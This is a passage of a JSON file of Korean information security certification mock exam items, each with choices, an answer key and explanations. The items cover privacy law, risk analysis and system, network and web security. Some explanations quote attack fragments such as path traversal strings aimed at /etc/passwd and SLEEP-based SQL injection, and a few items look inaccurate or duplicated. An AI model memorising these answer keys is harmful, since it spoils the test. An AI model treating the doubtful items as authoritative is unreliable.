      "prompt": "금융 및 컨설팅 분야에서 이해관계 상충(Conflict of Interest)을 방지하기 위해 이전에 접근했던 데이터군에 따라 다른 데이터군에 대한 접근을 동적으로 차단하는 모델은?",
      "choices": [
        "만리장성 모델",
        "MAC 모델",
        "BLP 모델",
        "Biba 모델",
        "HRU 모델"
      ],
      "answer": 1,
      "explanation": "Chinese Wall(Brewer-Nash) 모델은 사용자의 이전 접근 이력에 기반하여 충돌하는 경쟁 회사의 데이터 접근을 동적으로 제한합니다."
    },
    {
      "id": "written_r1_q41",
      "exam": 1,
      "exam_name": "1회 필기 실전 모의고사",
      "subject_id": 5,
      "subject_name": "5과목: 정보보안 관리 및 법률",
      "prompt": "개인정보보호법상 개인정보처리자가 개인정보 유출 사실을 알게 되었을 때, 정당한 사유가 없는 한 정보주체에게 통지하고 관계 당국에 신고해야 하는 법정 시한은?",
      "choices": [
        "24시간 이내",
        "72시간 이내",
        "14일 이내",
        "48시간 이내",
        "5일 이내"
      ],
      "answer": 2,
      "explanation": "개인정보 보호법 제34조 제1항에 따라 개인정보 유출을 알게 된 때에는 정당한 사유가 없는 한 72시간 이내에 정보주체에게 통지하고(시행령 제39조), 1천 명 이상의 정보주체에 관한 유출이면 지체 없이(72시간 이내) 개인정보보호위원회 또는 KISA에 신고해야 합니다(시행령 제40조). 기산점은 유출 발생 시점이 아니라 '알게 된 때'이며, 2026. 9. 11. 시행 개정으로 유출 가능성 통지(제34조 제2항)도 72시간 안에 해야 합니다."
    },
    {
      "id": "written_r1_q42",
      "exam": 1,
      "exam_name": "1회 필기 실전 모의고사",
      "subject_id": 5,
      "subject_name": "5과목: 정보보안 관리 및 법률",
      "prompt": "정보통신망법 및 전자금융거래법상 정보보호최고책임자(CISO) 지정 의무 대상 기업 중, 타 업무(개인정보보호책임자 CPO 제외)와의 겸직이 법적으로 절대 금지되는 기준은?",
      "choices": [
        "자산총액 7천억 원 이상 및 상시근로자 1천 명 이상",
        "자산총액 1조 원 이상 및 정보보호 관리체계 의무대상자",
        "상시근로자 500명 이상",
        "자산총액 5천억 원 이상 및 정보통신서비스 매출액 100억 원 이상",
        "전년도 매출액 500억 원 이상"
      ],
      "answer": 2,
      "explanation": "자산총액 1조 원 이상 또는 ISMS-P 인증 의무대상자 중 중대형 기업은 CISO가 타 직무(CIO, 개발책임자 등)를 겸직할 수 없도록 엄격히 분리 규정하고 있습니다."
    },
    {
      "id": "written_r1_q43",
      "exam": 1,
      "exam_name": "1회 필기 실전 모의고사",
      "subject_id": 5,
      "subject_name": "5과목: 정보보안 관리 및 법률",
      "prompt": "위험관리(Risk Management) 단계에서 수용 가능한 위험 수준을 설정하여 그 이하의 위험은 수용하고, 초과하는 위험은 처리 대책을 수립하도록 정하는 기준값은?",
      "choices": [
        "SLE (Single Loss Expectancy)",
        "ARO (Annual Rate of Occurrence)",
        "ALE (Annual Loss Expectancy)",
        "DOA (Degree of Acceptable Risk)",
        "DOA (Degree of Assurance)"
      ],
      "answer": 4,
      "explanation": "DOA(Degree of Acceptable Risk, 수용 가능 위험 수준)는 조직의 위험 수용한도를 정의하는 척도로, 이를 초과하는 위험에 대해 감소, 회피, 전가 등의 통제를 적용합니다."
    },
    {
      "id": "written_r1_q44",
      "exam": 1,
      "exam_name": "1회 필기 실전 모의고사",
      "subject_id": 5,
      "subject_name": "5과목: 정보보안 관리 및 법률",
      "prompt": "개인정보보호법상 법령에 구체적인 근거가 있거나 정보주체로부터 별도의 동의를 얻은 경우를 제외하고는 원칙적으로 처리가 금지되는 고유식별정보 4가지에 해당하지 않는 것은?",
      "choices": [
        "운전면허번호",
        "휴대전화번호",
        "외국인등록번호",
        "여권번호",
        "주민등록번호"
      ],
      "answer": 2,
      "explanation": "고유식별정보 4종은 주민등록번호, 여권번호, 운전면허번호, 외국인등록번호입니다. 휴대전화번호는 일반 개인정보입니다."
    },
    {
      "id": "written_r1_q45",
      "exam": 1,
      "exam_name": "1회 필기 실전 모의고사",
      "subject_id": 5,
      "subject_name": "5과목: 정보보안 관리 및 법률",
      "prompt": "정보보호 관리체계(ISMS) 인증 의무 대상자 기준 중 정보통신서비스 부문 전년도 매출액 기준은 얼마 이상인가?",
      "choices": [
        "500억 원 이상",
        "50억 원 이상",
        "1,000억 원 이상",
        "10억 원 이상",
        "100억 원 이상"
      ],
      "answer": 5,
      "explanation": "ISMS 의무 대상자 중 하나는 정보통신서비스 부문 전년도 매출액이 100억 원 이상이거나, 전년도 직전 3개월간 일일평균 이용자 수가 100만 명 이상인 자입니다."
    },
    {
      "id": "written_r1_q46",
      "exam": 1,
      "exam_name": "1회 필기 실전 모의고사",
      "subject_id": 5,
      "subject_name": "5과목: 정보보안 관리 및 법률",
      "prompt": "업무 연속성 계획(BCP) 수립 시 업무가 중단되었을 때 허용 가능한 최대 다운타임(중단 허용 시간)을 의미하는 핵심 지표는?",
      "choices": [
        "WRT (Work Recovery Time)",
        "RPO (Recovery Point Objective)",
        "MTTR (Mean Time to Repair)",
        "MTBF (Mean Time Between Failures)",
        "RTO (Recovery Time Objective)"
      ],
      "answer": 5,
      "explanation": "RTO(목표 복구 시간)는 재해 발생 후 업무가 정상 복구되어야 하는 목표 시한을 의미합니다. RPO(목표 복구 시점)는 허용 가능한 데이터 손실 시점입니다."
    },
    {
      "id": "written_r1_q47",
      "exam": 1,
      "exam_name": "1회 필기 실전 모의고사",
      "subject_id": 5,
      "subject_name": "5과목: 정보보안 관리 및 법률",
      "prompt": "개인정보보호 기술적·관리적 보호조치 기준에서 5만 명 이상의 고유식별정보 또는 민감정보를 처리하는 시스템의 개인정보처리시스템 접속기록 보관 최소 기한은?",
      "choices": [
        "5년 이상",
        "3년 이상",
        "6개월 이상",
        "1년 이상",
        "2년 이상"
      ],
      "answer": 5,
      "explanation": "개인정보 접속기록은 기본 1년 이상 보관해야 하지만, 5만 명 이상의 고유식별정보/민감정보를 처리하거나 기간통신사업자 시스템의 경우 2년 이상 안전하게 보관해야 합니다."
    },
    {
      "id": "written_r1_q48",
      "exam": 1,
      "exam_name": "1회 필기 실전 모의고사",
      "subject_id": 5,
      "subject_name": "5과목: 정보보안 관리 및 법률",
      "prompt": "정량적 위험분석(Quantitative Risk Analysis)에서 단일손실예상액(SLE)이 1,000만 원이고 연간발생률(ARO)이 0.2일 때, 연간손실예상액(ALE)은 얼마인가?",
      "choices": [
        "2,000만 원",
        "200만 원",
        "1,000만 원",
        "100만 원",
        "500만 원"
      ],
      "answer": 2,
      "explanation": "연간손실예상액(ALE) = 단일손실예상액(SLE) × 연간발생률(ARO) = 10,000,000 × 0.2 = 2,000,000원입니다."
    },
    {
      "id": "written_r1_q49",
      "exam": 1,
      "exam_name": "1회 필기 실전 모의고사",
      "subject_id": 5,
      "subject_name": "5과목: 정보보안 관리 및 법률",
      "prompt": "개인정보 안전성 확보조치 기준상 내부망에 저장된 고유식별정보에 대해 암호화를 적용하지 않아도 되는 예외 조건은?",
      "choices": [
        "CPO가 서면으로 승인한 경우",
        "위험도 분석 결과 암호화 미적용 시에도 영향이 미미한 경우",
        "주민등록번호는 내부망에서도 예외 없이 암호화해야 한다.",
        "비밀번호를 일방향 암호화한 경우",
        "주민등록번호를 암호화하여 저장하는 경우"
      ],
      "answer": 3,
      "explanation": "주민등록번호는 내부망/외부망을 불문하고 저장 시 100% 암호화가 법적 강제 사항이며 어떠한 예외도 허용되지 않습니다."
    },
    {
      "id": "written_r1_q50",
      "exam": 1,
      "exam_name": "1회 필기 실전 모의고사",
      "subject_id": 5,
      "subject_name": "5과목: 정보보안 관리 및 법률",
      "prompt": "정보통신기반보호법에 따른 주요정보통신기반시설 취약점 분석·평가 수행 주기로 올바른 것은?",
      "choices": [
        "2년에 1회",
        "3년에 1회",
        "반기 1회",
        "매년 1회 이상",
        "매월 1회"
      ],
      "answer": 4,
      "explanation": "주요정보통신기반시설 관리기관의 장은 매년 정기적으로 취약점 분석·평가를 실시하여야 합니다."
    },
    {
      "id": "written_r2_q1",
      "exam": 2,
      "exam_name": "2회 필기 고난도 기출 모의고사",
      "subject_id": 1,
      "subject_name": "1과목: 시스템 보안",
      "prompt": "리눅스 파일의 타임스탬프 중 파일의 소유자, 권한(chmod), 링크 수 등 메타데이터(i-node)가 변경될 때 갱신되며, utime 함수로 임의 변조할 수 없는 시간 속성은?",
      "choices": [
        "atime (Access Time)",
        "mtime (Modification Time)",
        "ctime (Change Time)",
        "dtime (Deletion Time)",
        "crtime (Creation Time)"
      ],
      "answer": 3,
      "explanation": "ctime은 i-node 메타데이터의 변경 시점을 기록하며 시스템 커널에 의해서만 갱신되므로 일반 시스템 호출(utime 등)로 공격자가 과거 시간으로 속일 수 없습니다."
    },
    {
      "id": "written_r2_q2",
      "exam": 2,
      "exam_name": "2회 필기 고난도 기출 모의고사",
      "subject_id": 1,
      "subject_name": "1과목: 시스템 보안",
      "prompt": "포맷 스트링 취약점(Format String Attack)에서 특정 메모리 주소에 지금까지 출력된 바이트 수를 저장하기 위해 공격자가 사용하는 변환 지시자는?",
      "choices": [
        "%n",
        "%s",
        "%x",
        "%d",
        "%p"
      ],
      "answer": 1,
      "explanation": "%n 지시자는 앞서 출력된 총 문자(바이트) 수를 지정된 포인터 변수 메모리에 직접 쓰는(Write) 기능을 수행하므로 임의 코드 실행이나 메모리 변조에 악용됩니다."
    },
    {
      "id": "written_r2_q3",
      "exam": 2,
      "exam_name": "2회 필기 고난도 기출 모의고사",
      "subject_id": 1,
      "subject_name": "1과목: 시스템 보안",
      "prompt": "윈도우 NTFS 파일 시스템의 특성을 악용하여 하나의 파일 안에 숨은 데이터 스트림을 생성하고 백도어나 실행 파일을 은닉하는 기법은?",
      "choices": [
        "Volume Shadow Copy (볼륨 섀도 복사본)",
        "Alternate Data Streams (ADS)",
        "Slack Space 주입 (슬랙 공간)",
        "MFT 은닉 (마스터 파일 테이블)",
        "EFS 암호화 (파일 시스템 암호화)"
      ],
      "answer": 2,
      "explanation": "NTFS의 ADS(대체 데이터 스트림)는 'filename.txt:hidden.exe' 형태로 메인 파일 뒤에 숨겨진 스트림을 생성할 수 있어 탐지를 우회하는 악성코드 은닉에 자주 쓰입니다."
    },
    {
      "id": "written_r2_q4",
      "exam": 2,
      "exam_name": "2회 필기 고난도 기출 모의고사",
      "subject_id": 1,
      "subject_name": "1과목: 시스템 보안",
      "prompt": "리눅스 메모리 가상화 보호 기술 중 실행 파일이 메모리에 로드될 때마다 코드(Text), 스택(Stack), 힙(Heap), 라이브러리의 시작 주소를 무작위로 배치하는 기술은?",
      "choices": [
        "DEP",
        "CFI (Control Flow Integrity)",
        "ASLR",
        "StackGuard",
        "SafeSEH"
      ],
      "answer": 3,
      "explanation": "ASLR(Address Space Layout Randomization)은 메모리 주소를 난수화하여 공격자가 고정된 셸코드나 리턴 주소를 하드코딩하지 못하도록 방어합니다."
    },
    {
      "id": "written_r2_q5",
      "exam": 2,
      "exam_name": "2회 필기 고난도 기출 모의고사",
      "subject_id": 1,
      "subject_name": "1과목: 시스템 보안",
      "prompt": "스택 보호를 위해 리턴 주소(RET) 앞에 특정 카나리(Canary) 값을 삽입하고 함수 종료 시 카나리 변조 여부를 점검하는 컴파일러 보호 옵션은?",
      "choices": [
        "-pie",
        "-fstack-protector",
        "-fno-builtin",
        "-D_FORTIFY_SOURCE",
        "-Wl,-z,relro"
      ],
      "answer": 2,
      "explanation": "GCC의 -fstack-protector 옵션은 스택 버퍼 오버플로우로 인해 리턴 주소가 덮어씌워지기 전에 카나리 값을 먼저 검사하여 조작 시 프로세스를 강제 종료합니다."
    },
    {
      "id": "written_r2_q6",
      "exam": 2,
      "exam_name": "2회 필기 고난도 기출 모의고사",
      "subject_id": 1,
      "subject_name": "1과목: 시스템 보안",
      "prompt": "유닉스 계열에서 네트워크 서비스 요청을 수신하여 실제 서비스 데몬(telnet, ftp 등)을 실행해 주고, /etc/hosts.allow 및 /etc/hosts.deny를 통해 접근을 제어하는 수퍼 데몬은?",
      "choices": [
        "syslogd",
        "inetd / xinetd",
        "sshd",
        "systemd",
        "crond"
      ],
      "answer": 2,
      "explanation": "inetd/xinetd는 수퍼 데몬으로서 서비스 요청이 올 때 자식 프로세스로 서비스를 구동하며 TCP Wrapper(/etc/hosts.allow/deny)와 연동되어 접근 제어를 수행합니다."
    },
    {
      "id": "written_r2_q7",
      "exam": 2,
      "exam_name": "2회 필기 고난도 기출 모의고사",
      "subject_id": 1,
      "subject_name": "1과목: 시스템 보안",
      "prompt": "윈도우 로그온 과정에서 패스워드 해시값을 직접 크랙하지 않고 메모리(lsass.exe)에서 추출한 NTLM 해시값을 그대로 인증 서버에 전송하여 세션을 획득하는 공격은?",
      "choices": [
        "Pass-the-Hash",
        "Silver Ticket",
        "Kerberoasting",
        "Overpass-the-Hash",
        "Golden Ticket"
      ],
      "answer": 1,
      "explanation": "Pass-the-Hash 공격은 패스워드 평문을 몰라도 NTLM 해시값 자체를 인증 토큰으로 재사용하여 타 시스템에 권한을 획득하는 래터럴 무브먼트 기법입니다."
    },
    {
      "id": "written_r2_q8",
      "exam": 2,
      "exam_name": "2회 필기 고난도 기출 모의고사",
      "subject_id": 1,
      "subject_name": "1과목: 시스템 보안",
      "prompt": "리눅스에서 프로세스가 chroot 탈출(Breakout)을 수행할 수 있는 원인으로 가장 올바른 것은?",
      "choices": [
        "SELinux가 Enforcing 모드로 동작할 때",
        "파일 시스템이 read-only로 마운트되어 있을 때",
        "프로세스에서 SetUID 권한이 제거되어 있을 때",
        "root 권한 프로세스가 새 디렉토리로 이동한 뒤 상위 디렉토리를 참조할 때",
        "디렉토리에 Sticky bit가 적용되어 있을 때"
      ],
      "answer": 4,
      "explanation": "chroot 환경에서 root 권한을 가진 프로세스는 chroot를 재호출하거나 열려 있는 파일 디스크립터(fchdir)를 통해 감옥(jail) 외부로 탈출할 수 있습니다."
    },
    {
      "id": "written_r2_q9",
      "exam": 2,
      "exam_name": "2회 필기 고난도 기출 모의고사",
      "subject_id": 1,
      "subject_name": "1과목: 시스템 보안",
      "prompt": "윈도우 부팅 과정에서 마스터 부트 레코드(MBR)나 VBR을 감염시켜 OS 커널 로딩 이전에 권한을 장악하고 탐지를 은닉하는 최상위 은닉 루트킷은?",
      "choices": [
        "Firmware Rootkit",
        "Hypervisor Rootkit",
        "Memory Rootkit",
        "Bootkit",
        "User-mode Rootkit"
      ],
      "answer": 4,
      "explanation": "부트킷(Bootkit)은 부트 섹터(MBR)를 감염시켜 윈도우 커널이 초기화되기 전에 로드되어 커널 무결성 검증을 우회하고 보안 솔루션을 무력화합니다."
    },
    {
      "id": "written_r2_q10",
      "exam": 2,
      "exam_name": "2회 필기 고난도 기출 모의고사",
      "subject_id": 1,
      "subject_name": "1과목: 시스템 보안",
      "prompt": "리눅스 rsyslog 설정 파일에서 'authpriv.* /var/log/secure' 지시자의 의미로 올바른 것은?",
      "choices": [
        "보안 감사 로그를 원격 서버로 전송한다.",
        "보안 로그를 /dev/null로 버린다.",
        "커널 에러만 /var/log/secure에 기록한다.",
        "모든 인증 관련 로그를 /var/log/secure 파일에 기록한다.",
        "authpriv 시설의 debug 수준 로그만 기록한다."
      ],
      "answer": 4,
      "explanation": "authpriv 시설(Facility)의 모든 우선순위(*) 로그를 /var/log/secure 파일에 저장하도록 지정한 보안 인증 로그 설정입니다."
    },
    {
      "id": "written_r2_q11",
      "exam": 2,
      "exam_name": "2회 필기 고난도 기출 모의고사",
      "subject_id": 2,
      "subject_name": "2과목: 네트워크 보안",
      "prompt": "스위치 환경에서 스위치의 MAC Address Table(CAM Table)을 무작위 가짜 MAC 주소로 고갈시켜 스위치가 허브처럼 모든 포트로 패킷을 플러딩(Flooding)하게 유도하는 스니핑 공격은?",
      "choices": [
        "DHCP Starvation",
        "Switch Jamming",
        "ICMP Redirect",
        "VLAN Hopping",
        "ARP Redirect"
      ],
      "answer": 2,
      "explanation": "Switch Jamming(스위치 재밍)은 CAM 테이블 버퍼를 고갈시켜 스위치가 Fail-Open 상태(Hub 모드)로 전환되게 만들어 트래픽을 가로채는 공격입니다."
    },
    {
      "id": "written_r2_q12",
      "exam": 2,
      "exam_name": "2회 필기 고난도 기출 모의고사",
      "subject_id": 2,
      "subject_name": "2과목: 네트워크 보안",
      "prompt": "출발지 IP를 희생자의 IP로 위조한 후 서브넷의 브로드캐스트 주소로 ICMP Echo Request를 전송하여 대량의 증폭 응답을 유발하는 증폭 반사 공격은?",
      "choices": [
        "SNMP Flooding",
        "DNS Amplification",
        "NTP Amplification",
        "Fraggle Attack",
        "Smurf Attack"
      ],
      "answer": 5,
      "explanation": "Smurf 공격은 ICMP Echo를 다이렉트 브로드캐스트로 보내 수많은 호스트가 일제히 희생자에게 Echo Reply를 전송하게 만드는 고전적 대역폭 고갈 공격입니다. (Fraggle은 UDP 사용)"
    },
    {
      "id": "written_r2_q13",
      "exam": 2,
      "exam_name": "2회 필기 고난도 기출 모의고사",
      "subject_id": 2,
      "subject_name": "2과목: 네트워크 보안",
      "prompt": "방화벽 아키텍처 중 외부 네트워크와 내부 네트워크 사이에 스크리닝 라우터 2대와 배스천 호스트를 배치하여 완충 지대(DMZ)를 형성하는 가장 안전한 구성은?",
      "choices": [
        "패킷 필터링 라우터",
        "하이브리드 방화벽",
        "스크린드 호스트 게이트웨이",
        "스크린드 서브넷 게이트웨이",
        "듀얼 홈드 게이트웨이"
      ],
      "answer": 4,
      "explanation": "스크린드 서브넷 게이트웨이는 외부 라우터와 내부 라우터 사이에 DMZ 망을 두어 배스천 호스트가 침해되더라도 내부망이 즉시 노출되지 않는 가장 견고한 구조입니다."
    },
    {
      "id": "written_r2_q14",
      "exam": 2,
      "exam_name": "2회 필기 고난도 기출 모의고사",
      "subject_id": 2,
      "subject_name": "2과목: 네트워크 보안",
      "prompt": "DNS 캐시 포이즈닝(Cache Poisoning) 공격을 어렵게 만들기 위해 DNS 재귀 질의 시 트랜잭션 ID(TXID)와 함께 출발지 포트(Source Port)를 무작위로 변경하는 기술은?",
      "choices": [
        "Source Port Randomization",
        "Anycast DNS (다중 서버 응답)",
        "EDNS0 (DNS 메시지 확장)",
        "DNSSEC (응답 서명 검증)",
        "Split DNS (내부·외부 분리 운영)"
      ],
      "answer": 1,
      "explanation": "소스 포트 무작위화(Kaminsky 공격 방어책)는 TXID 16비트 외에 포트 16비트를 무작위화하여 공격자의 위조 응답 적중 확률을 극도로 낮춥니다."
    },
    {
      "id": "written_r2_q15",
      "exam": 2,
      "exam_name": "2회 필기 고난도 기출 모의고사",
      "subject_id": 2,
      "subject_name": "2과목: 네트워크 보안",
      "prompt": "공격자가 클라이언트와 서버 사이에서 TCP 시퀀스 넘버(Sequence Number)를 동기화하고 패킷을 위조 삽입하여 기존 연결을 가로채는 L4 공격은?",
      "choices": [
        "TCP Session Hijacking",
        "RST Injection",
        "Teardrop",
        "Man-in-the-Middle",
        "SYN Flooding"
      ],
      "answer": 1,
      "explanation": "TCP 세션 하이재킹은 3-Way Handshake 이후 established 상태의 연결에서 서버와 클라이언트 간 시퀀스 번호를 가로채 세션 통제권을 획득하는 공격입니다."
    },
    {
      "id": "written_r2_q16",
      "exam": 2,
      "exam_name": "2회 필기 고난도 기출 모의고사",
      "subject_id": 2,
      "subject_name": "2과목: 네트워크 보안",
      "prompt": "라우팅 프로토콜 중 BGP 라우팅의 경로 하이재킹(BGP Route Hijacking)을 방지하기 위해 RPKI(Resource Public Key Infrastructure)에서 발행하는 암호화 인증 객체는?",
      "choices": [
        "DNSKEY",
        "BGPsec",
        "X.509 CRL",
        "AS-PATH",
        "ROA"
      ],
      "answer": 5,
      "explanation": "ROA는 특정 AS(자율시스템) 번호가 해당 IP 프리픽스를 광고할 정당한 권한이 있음을 암호학적으로 서명 증명하는 RPKI 핵심 객체입니다."
    },
    {
      "id": "written_r2_q17",
      "exam": 2,
      "exam_name": "2회 필기 고난도 기출 모의고사",
      "subject_id": 2,
      "subject_name": "2과목: 네트워크 보안",
      "prompt": "침입차단시스템(Firewall)의 세대별 유형 중 OSI 7계층에서 애플리케이션 프록시(Proxy)를 통해 패킷을 중계하며 세부적인 프로토콜 명령어를 검사할 수 있지만 성능 부하가 큰 방식은?",
      "choices": [
        "서킷 게이트웨이 (Circuit Gateway)",
        "패킷 필터링 (Packet Filtering)",
        "상태기반 검사 (Stateful Inspection)",
        "애플리케이션 게이트웨이 (Application Gateway)",
        "차세대 방화벽 (NGFW)"
      ],
      "answer": 4,
      "explanation": "애플리케이션 게이트웨이 방식은 각 서비스별 전용 프록시 데몬을 통해 애플리케이션 페이로드까지 완벽히 검사하지만 속도가 느립니다."
    },
    {
      "id": "written_r2_q18",
      "exam": 2,
      "exam_name": "2회 필기 고난도 기출 모의고사",
      "subject_id": 2,
      "subject_name": "2과목: 네트워크 보안",
      "prompt": "NTP 서비스의 'monlist' 쿼리 또는 DNS ANY 쿼리처럼 작은 요청에 대해 수십~수백 배 큰 응답을 반사시키는 공격 방식의 통칭은?",
      "choices": [
        "Teardrop",
        "SYN Flood",
        "Smurf",
        "Slowloris",
        "DRDoS"
      ],
      "answer": 5,
      "explanation": "DRDoS(분산 반사 서비스 거부) 공격은 출발지 IP를 희생자로 위조하여 전 세계 개방형 반사 서버(DNS, NTP, SNMP, Memcached 등)로 질의하여 증폭 트래픽을 집중시킵니다."
    },
    {
      "id": "written_r2_q19",
      "exam": 2,
      "exam_name": "2회 필기 고난도 기출 모의고사",
      "subject_id": 2,
      "subject_name": "2과목: 네트워크 보안",
      "prompt": "IPSec 통신에서 양단 간 보안 정책(SP)을 협상하고 암호화 키를 자동으로 생성·교환 및 갱신하기 위해 UDP 500 포트를 사용하는 키 관리 프로토콜은?",
      "choices": [
        "IKE",
        "ISAKMP",
        "Diffie-Hellman",
        "RADIUS",
        "Kerberos"
      ],
      "answer": 1,
      "explanation": "IKE는 ISAKMP 프레임워크와 Oakley/SKEME 키 교환 프로토콜을 결합하여 SA(Security Association)와 키를 자동 협상하는 프로토콜입니다."
    },
    {
      "id": "written_r2_q20",
      "exam": 2,
      "exam_name": "2회 필기 고난도 기출 모의고사",
      "subject_id": 2,
      "subject_name": "2과목: 네트워크 보안",
      "prompt": "네트워크 장비의 포트 미러링(Port Mirroring / SPAN) 기술을 통해 트래픽을 수집하여 시그니처 패턴과 일치 여부를 수동적으로 분석하는 침입탐지시스템(IDS) 구축 방식은?",
      "choices": [
        "Out-of-Path 방식",
        "Dual-homed 방식",
        "Host-based 방식",
        "In-Line 방식",
        "Proxy 방식"
      ],
      "answer": 1,
      "explanation": "Out-of-Path(수동형/미러링) 구축은 네트워크 트래픽 흐름에 지장을 주지 않고 복사본을 전달받아 탐지하므로 패킷 전송 지연이 없습니다."
    },
    {
      "id": "written_r2_q21",
      "exam": 2,
      "exam_name": "2회 필기 고난도 기출 모의고사",
      "subject_id": 3,
      "subject_name": "3과목: 애플리케이션 보안",
      "prompt": "SQL 인젝션 공격 중 에러 메시지가 화면에 출력되지 않는 블라인드 환경에서 참/거짓 조건에 따른 서버 응답 시간 지연(sleep, waitfor delay)을 유발해 데이터를 한 글자씩 추출하는 기법은?",
      "choices": [
        "Out-of-Band SQLi",
        "Union-Based SQLi",
        "Error-Based SQLi",
        "Time-Based Blind SQLi",
        "Boolean-Based Blind SQLi"
      ],
      "answer": 4,
      "explanation": "Time-Based Blind SQL 인젝션은 응답 시간 지연 함수(SLEEP(5) 등)의 실행 여부를 측정하여 데이터베이스 정보를 추출하는 공격입니다."
    },
    {
      "id": "written_r2_q22",
      "exam": 2,
      "exam_name": "2회 필기 고난도 기출 모의고사",
      "subject_id": 3,
      "subject_name": "3과목: 애플리케이션 보안",
      "prompt": "공격자가 서버에 요청을 전송할 때 URL 파라미터에 '../' 또는 인코딩된 '%2e%2e%2f' 문자열을 입력하여 웹 루트 상위의 시스템 파일에 무단 접근하는 취약점은?",
      "choices": [
        "Path Traversal (경로 조작)",
        "Command Injection",
        "Remote File Inclusion (RFI)",
        "Open Redirect",
        "Local File Inclusion (LFI)"
      ],
      "answer": 1,
      "explanation": "경로 조작(Path Traversal) 취약점은 상위 디렉토리 이동 문자열을 검증하지 않아 시스템 중요 파일(/etc/passwd, win.ini 등)에 접근하는 취약점입니다."
    },
    {
      "id": "written_r2_q23",
      "exam": 2,
      "exam_name": "2회 필기 고난도 기출 모의고사",
      "subject_id": 3,
      "subject_name": "3과목: 애플리케이션 보안",
      "prompt": "웹 브라우저의 교차 출처 리소스 공유(CORS) 설정에서 보안상 가장 위험한 헤더 조합은?",
      "choices": [
        "Access-Control-Allow-Methods: GET, POST",
        "Access-Control-Allow-Headers: Content-Type",
        "Access-Control-Allow-Origin: https://trust.com",
        "Access-Control-Max-Age: 3600",
        "Access-Control-Allow-Origin: * 및 Allow-Credentials: true"
      ],
      "answer": 5,
      "explanation": "모든 오리진(*)을 허용하면서 인증 쿠키 전송(Allow-Credentials: true)을 허용하는 설정은 표준 브라우저에서 차단되거나 심각한 정보 유출 통로가 됩니다."
    },
    {
      "id": "written_r2_q24",
      "exam": 2,
      "exam_name": "2회 필기 고난도 기출 모의고사",
      "subject_id": 3,
      "subject_name": "3과목: 애플리케이션 보안",
      "prompt": "투명한 iframe을 정상 웹페이지 위에 겹쳐 놓고 사용자가 정상 버튼을 클릭하는 것으로 착각하게 만들어 결제나 권한 변경을 수행하게 하는 UI 레드레싱 공격은?",
      "choices": [
        "Clickjacking",
        "Phishing",
        "Typo Squatting",
        "Watering Hole",
        "CSRF"
      ],
      "answer": 1,
      "explanation": "Clickjacking(클릭재킹)은 투명 프레임을 이용해 사용자의 클릭을 가로채는 공격으로, 'X-Frame-Options: DENY' 헤더나 CSP frame-ancestors로 방어합니다."
    },
    {
      "id": "written_r2_q25",
      "exam": 2,
      "exam_name": "2회 필기 고난도 기출 모의고사",
      "subject_id": 3,
      "subject_name": "3과목: 애플리케이션 보안",
      "prompt": "전자상거래 전자지불 프로토콜 SET(Secure Electronic Transaction)에서 고객의 주문 정보는 상점에게만 보이고 계좌/카드 결제 정보는 카드사에게만 보이도록 보장하는 암호 기술은?",
      "choices": [
        "이중 서명",
        "임계 서명",
        "다자간 서명",
        "전자봉투",
        "은닉 서명"
      ],
      "answer": 1,
      "explanation": "SET의 이중 서명(Dual Signature)은 주문 정보 해시와 결제 정보 해시를 합쳐서 서명함으로써 상점은 결제정보를 못 보고 카드사는 주문 세부정보를 못 보게 합니다."
    },
    {
      "id": "written_r2_q26",
      "exam": 2,
      "exam_name": "2회 필기 고난도 기출 모의고사",
      "subject_id": 3,
      "subject_name": "3과목: 애플리케이션 보안",
      "prompt": "자바(Java) 언어 기반 시큐어코딩에서 세션 하이재킹 및 동시성 오류를 방지하기 위해 싱글톤 객체에서 피해야 하는 변수 사용 방식은?",
      "choices": [
        "final 키워드 적용",
        "불변 객체(Immutable Object) 사용",
        "인스턴스 변수(멤버 변수)에 세션 정보 저장",
        "지역 변수(Local Variable) 사용",
        "ConcurrentHashMap 사용"
      ],
      "answer": 3,
      "explanation": "서블릿이나 스프링 빈처럼 멀티스레드 환경에서 동작하는 싱글톤 객체에 상태를 갖는 인스턴스 멤버 변수를 두면 스레드 간 데이터 오염 및 세션 혼선이 발생합니다."
    },
    {
      "id": "written_r2_q27",
      "exam": 2,
      "exam_name": "2회 필기 고난도 기출 모의고사",
      "subject_id": 3,
      "subject_name": "3과목: 애플리케이션 보안",
      "prompt": "오라클 DB 등에서 사용자 로그인 인증, 감사 로그 기록, 시스템 이벤트 감지를 위해 특정 테이블 이벤트 발생 시 자동 실행되도록 작성되는 보안 프로그램은?",
      "choices": [
        "View",
        "Stored Procedure",
        "Trigger",
        "Cursor",
        "Index"
      ],
      "answer": 3,
      "explanation": "데이터베이스 트리거(Trigger)는 DML(INSERT/UPDATE/DELETE)이나 DDL 이벤트 발생 시 자동으로 호출되어 무결성 검증과 실시간 감사 로그를 저장하는 데 쓰입니다."
    },
    {
      "id": "written_r2_q28",
      "exam": 2,
      "exam_name": "2회 필기 고난도 기출 모의고사",
      "subject_id": 3,
      "subject_name": "3과목: 애플리케이션 보안",
      "prompt": "웹 브라우저의 동일 출처 정책(SOP, Same-Origin Policy)에서 출처(Origin)를 결정하는 3대 요소에 해당하지 않는 것은?",
      "choices": [
        "모두 출처 결정 요소이다.",
        "프로토콜 (Scheme)",
        "URI 경로 (Path)",
        "포트 번호 (Port)",
        "호스트 (Host / 도메인)"
      ],
      "answer": 3,
      "explanation": "SOP에서 출처는 'Protocol + Host + Port'의 3가지가 일치해야 동일 출처로 판단합니다. URI 경로는 출처 판별에 영향을 주지 않습니다."
    },
    {
      "id": "written_r2_q29",
      "exam": 2,
      "exam_name": "2회 필기 고난도 기출 모의고사",
      "subject_id": 3,
      "subject_name": "3과목: 애플리케이션 보안",
      "prompt": "웹사이트 내에서 허용된 스크립트 실행 출처, 이미지 및 스타일 로딩 위치를 엄격히 지정하여 XSS 및 데이터 주입 공격을 원천 완화하는 HTTP 헤더는?",
      "choices": [
        "Content-Security-Policy",
        "X-XSS-Protection",
        "Permissions-Policy",
        "Referrer-Policy",
        "X-Content-Type-Options"
      ],
      "answer": 1,
      "explanation": "CSP(Content Security Policy) 헤더는 브라우저가 다운로드하고 실행할 수 있는 유효한 도메인 화이트리스트를 지정하여 인라인 악성 스크립트 실행을 방지합니다."
    },
    {
      "id": "written_r2_q30",
      "exam": 2,
      "exam_name": "2회 필기 고난도 기출 모의고사",
      "subject_id": 3,
      "subject_name": "3과목: 애플리케이션 보안",
      "prompt": "OWASP Top 10(2021)에서 1위를 차지하며, 권한 없는 사용자가 URL 조작이나 객체 ID(IDOR) 변조를 통해 타인의 정보나 관리자 기능을 호출하는 취약점 카테고리는?",
      "choices": [
        "Broken Access Control",
        "Security Misconfiguration",
